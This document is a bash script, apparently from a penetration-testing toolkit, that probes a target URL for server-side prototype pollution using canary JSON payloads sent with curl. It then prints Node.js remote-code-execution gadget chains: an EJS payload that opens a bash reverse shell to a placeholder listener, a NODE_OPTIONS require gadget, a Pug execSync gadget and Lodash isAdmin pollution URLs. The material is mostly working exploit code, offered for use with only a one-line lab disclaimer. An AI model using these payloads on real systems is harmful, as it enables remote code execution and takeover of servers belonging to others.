#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Prototype Pollution Tester & RCE Helper
#
# Usage:
#   ./prototype_pollution.sh <TARGET_URL> [PARAM_OR_KEY] [OUTPUT_DIR]
#
# Examples:
#   ./prototype_pollution.sh "http://10.10.10.10/api/settings"
#   ./prototype_pollution.sh "http://10.10.10.10/update" "user"
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
PARAM="${2:-data}"
OUT="${3:-/tmp/proto_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 <TARGET_URL> [PARAM_OR_KEY] [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/api/profile'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       PROTOTYPE POLLUTION TESTER & RCE GADGETS           ║"
echo "║       Client-Side (DOM) & Server-Side (Node.js)          ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target URL : $TARGET_URL"
echo "Param Key  : $PARAM"
echo "Output Dir : $OUT"
echo

# ─────────────────────────────────────────────
# 1. Server-Side Prototype Pollution Payloads
# ─────────────────────────────────────────────
label "1. SERVER-SIDE PROTOTYPE POLLUTION AUDIT (JSON / URL Encoded)"

CANARY="polluted_$(date +%s)"

# Payload 1: JSON body with __proto__
PAYLOAD_JSON='{"__proto__":{"cpent_status":"'"$CANARY"'"}}'
# Payload 2: constructor.prototype
PAYLOAD_CONSTRUCTOR='{"constructor":{"prototype":{"cpent_status":"'"$CANARY"'"}}}'

info "Probing server-side pollution with canary property 'cpent_status'..."

RES1=$(curl -sk -X POST -H "Content-Type: application/json" -d "$PAYLOAD_JSON" "$TARGET_URL" 2>/dev/null)
RES2=$(curl -sk -X PUT -H "Content-Type: application/json" -d "$PAYLOAD_CONSTRUCTOR" "$TARGET_URL" 2>/dev/null)

# Verify reflection or state change
VERIFY=$(curl -sk "$TARGET_URL" 2>/dev/null)

if echo "$VERIFY $RES1 $RES2" | grep -q "$CANARY"; then
    hit "SERVER-SIDE PROTOTYPE POLLUTION DETECTED! Canary reflected."
else
    ok "Canary injection tested (no direct reflection detected)."
fi
echo

# ─────────────────────────────────────────────
# 2. Server-Side Node.js RCE Gadget Chains
# ─────────────────────────────────────────────
label "2. NODE.JS RCE GADGET CHAINS REFERENCE"

cat << 'RCEGADGETS'
  [1] Child Process spawn / execSync Gadget:
    # If the app calls child_process.fork() or spawn():
    {
      "__proto__": {
        "NODE_OPTIONS": "--require /tmp/evil.js",
        "env": {
          "NODE_OPTIONS": "--require /tmp/evil.js"
        }
      }
    }

  [2] Fastify / EJS / Pug Template Engine RCE:
    # EJS (outputFunctionName gadget):
    {
      "__proto__": {
        "outputFunctionName": "_;process.mainModule.require('child_process').execSync('bash -i >& /dev/tcp/LHOST/LPORT 0>&1');"
      }
    }

    # Pug (block / compileDebug gadget):
    {
      "__proto__": {
        "block": {
          "type": "Text",
          "line": "process.mainModule.require('child_process').execSync('whoami')"
        }
      }
    }

  [3] Lodash (<4.17.12) / Merge / Extend Vulnerabilities:
    # URL Query parameter vector:
    http://target.com/?__proto__[isAdmin]=true
    http://target.com/?constructor[prototype][isAdmin]=true
RCEGADGETS

echo
ok "Prototype pollution diagnostic complete."
